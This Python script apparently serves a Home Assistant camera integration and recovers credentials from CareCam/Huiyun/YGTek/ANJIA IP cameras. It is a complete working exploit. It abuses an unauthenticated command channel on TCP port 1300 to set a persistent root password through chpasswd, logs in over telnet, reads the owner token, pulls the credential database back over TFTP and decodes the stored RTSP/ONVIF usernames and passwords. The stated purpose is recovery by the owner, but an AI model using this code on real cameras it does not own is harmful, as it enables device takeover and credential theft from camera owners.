#!/usr/bin/env python3
"""Extract a CareCam / Huiyun / YGTek / ANJIA camera's secrets over the LAN,
with no phone app and no prior token.

It prints:
  - OwnerToken  : the credential this Home Assistant integration needs (port 16668)
  - RTSP/ONVIF users : the stream credentials (RTSP :8554, ONVIF :6688)

How it works: the firmware exposes an unauthenticated command channel on TCP 1300
(CVE-2026-51402). This script uses it to set a root password, logs in over telnet,
reads the token from the config file, and pulls the (obfuscated) credential DB over
TFTP to decode the RTSP/ONVIF users locally. The camera saves the new password in
/app/userdata/shadow, so it persists across reboots (anyone on the network can set
it the same way; keep the camera on a trusted network).

Usage:   python3 extract_credentials.py <camera-ip> [root-password]
Only run it against a camera you own.
"""
import base64, socket, struct, sys, threading, time, re, json

if len(sys.argv) < 2:
    sys.exit("usage: python3 extract_credentials.py <camera-ip> [root-password]")
CAM = sys.argv[1]
PW = sys.argv[2] if len(sys.argv) > 2 else "ha" + str(int(time.time()) % 100000)
TFTP_PORT = 6969
GROUPCFG = "/app/userdata/ZJCONF/config/groupcfg.db"
IPCDB = "/app/userdata/ipc.db"


def my_ip_for(host):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect((host, 1300)); ip = s.getsockname()[0]; s.close()
    return ip


MYIP = my_ip_for(CAM)


# ---- port 1300 (set root password) ------------------------------------------
def send_system(cmd):
    s = socket.create_connection((CAM, 1300), 3)
    s.sendall(f"<SYSTEM>{cmd}</SYSTEM>".encode()); s.settimeout(2)
    try:
        s.recv(200)
    except Exception:
        pass
    s.close()


# ---- telnet -----------------------------------------------------------------
def nego(s, data):
    i = 0; rsp = bytearray()
    while i < len(data):
        if data[i] == 0xff and i + 2 < len(data):
            cmd, opt = data[i + 1], data[i + 2]
            if cmd == 0xfd:
                rsp += bytes([0xff, 0xfc, opt])
            elif cmd == 0xfb:
                rsp += bytes([0xff, 0xfe, opt])
            i += 3
        else:
            i += 1
    if rsp:
        s.sendall(bytes(rsp))


def recv(s, t=2.5):
    s.settimeout(t); d = b""
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            d += c
    except socket.timeout:
        pass
    return d


def telnet_session():
    """Log in and return the open socket, or None if the password is not set."""
    s = socket.create_connection((CAM, 23), 5)
    nego(s, recv(s)); recv(s, 0.6)
    s.sendall(b"root\r\n"); time.sleep(0.4); recv(s)
    s.sendall(PW.encode() + b"\r\n"); time.sleep(1.0)
    r = recv(s)
    if b"incorrect" in r.lower() or b"login:" in r.lower():
        s.close()
        return None
    return s


def run(s, cmd, wait=1.3):
    s.sendall(cmd.encode() + b"\r\n"); time.sleep(wait)
    return recv(s).decode(errors="replace")


# ---- TFTP receiver (for the binary credential DB) ---------------------------
def tftp_receive(timeout=12):
    srv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", TFTP_PORT)); srv.settimeout(timeout)
    try:
        pkt, cli = srv.recvfrom(2048)
    except socket.timeout:
        srv.close(); return b""
    if struct.unpack(">H", pkt[:2])[0] != 2:
        srv.close(); return b""
    parts = pkt[2:].split(b"\x00"); rest = parts[2:]; opts = {}
    for i in range(0, len(rest) - 1, 2):
        if rest[i]:
            opts[rest[i].decode().lower()] = rest[i + 1].decode()
    blksize = int(opts.get("blksize", 512))
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.bind(("", 0))
    if opts:
        oack = bytearray(struct.pack(">H", 6))
        for k in ("blksize", "tsize"):
            if k in opts:
                oack += k.encode() + b"\x00" + opts[k].encode() + b"\x00"
        s.sendto(bytes(oack), cli)
    else:
        s.sendto(struct.pack(">HH", 4, 0), cli)
    s.settimeout(timeout)
    data = bytearray(); expected = 1; last = None; misses = 0
    while True:
        try:
            p, addr = s.recvfrom(blksize + 4)
        except socket.timeout:
            misses += 1
            if misses > 8:
                break
            if last:
                s.sendto(last, cli)
            continue
        misses = 0
        op, blk = struct.unpack(">HH", p[:4])
        if op != 3:
            continue
        if blk == (expected & 0xFFFF):
            data += p[4:]
            last = struct.pack(">HH", 4, blk); s.sendto(last, addr)
            expected += 1
            if len(p[4:]) < blksize:
                break
        else:
            s.sendto(struct.pack(">HH", 4, blk), addr)
    s.close(); srv.close()
    return bytes(data)


def decode_ipcdb(raw):
    """ipc.db records = base64( ~("key=value") ), newline-separated, 16-byte header,
    one length-prefix byte in front of each decoded record."""
    out = {}
    for ln in raw[0x10:].split(b"\n"):
        ln = ln.strip()
        if not ln:
            continue
        try:
            d = base64.b64decode(ln)
        except Exception:
            continue
        s = bytes((~c) & 0xff for c in d)[1:].decode("latin1")
        if "=" in s:
            k, v = s.split("=", 1)
            out[k] = v
    return out


def main():
    # 1) get a shell (set the root password via port 1300, retry; it is flaky)
    s = None
    try:
        s = telnet_session()
    except Exception:
        s = None
    for _ in range(4):
        if s:
            break
        try:
            send_system(f'echo "root:{PW}" | chpasswd')
            time.sleep(0.8)
            s = telnet_session()
        except Exception:
            s = None
        if not s:
            time.sleep(1.0)
    if not s:
        print(f"failed: no shell on {CAM}. The port-1300 backdoor can get stuck "
              f"after heavy use; power-cycle the camera and retry. "
              f"Check TCP 1300 and 23 are open.")
        sys.exit(1)

    # 2) OwnerToken from the config file
    token = ""
    m = re.search(r'"OwnerToken"\s*:\s*"([^"]*)"', run(s, f"cat {GROUPCFG}"))
    if m:
        token = m.group(1)

    # 3) pull the credential DB over TFTP and decode the RTSP/ONVIF users
    box = {}
    users = {}
    raw = None
    try:
        th = threading.Thread(target=lambda: box.__setitem__("raw", tftp_receive()))
        th.start(); time.sleep(0.3)
        run(s, f"cd /tmp; tftp -p -b 1400 -l {IPCDB} -r ipc.db {MYIP} {TFTP_PORT}", wait=3.0)
        th.join()
        raw = box.get("raw")
    except Exception:
        raw = None
    if raw:
        cfg = decode_ipcdb(raw)
        for i in range(4):
            u = cfg.get(f"user_name[{i}]"); p = cfg.get(f"user_password[{i}]")
            if u:
                users[u] = p

    s.sendall(b"exit\r\n"); s.close()

    print(f"camera:     {CAM}")
    print(f"OwnerToken: {token or '(not found)'}")
    if users:
        print("RTSP / ONVIF users (RTSP rtsp://<ip>:8554/profile0 , ONVIF <ip>:6688):")
        for u, p in users.items():
            print(f"  {u} / {p}")
    else:
        print("RTSP/ONVIF: could not read; model default is admin / admin123456")
    print(f"\n(root password '{PW}' is saved in /app/userdata/shadow and survives reboots)")


if __name__ == "__main__":
    main()
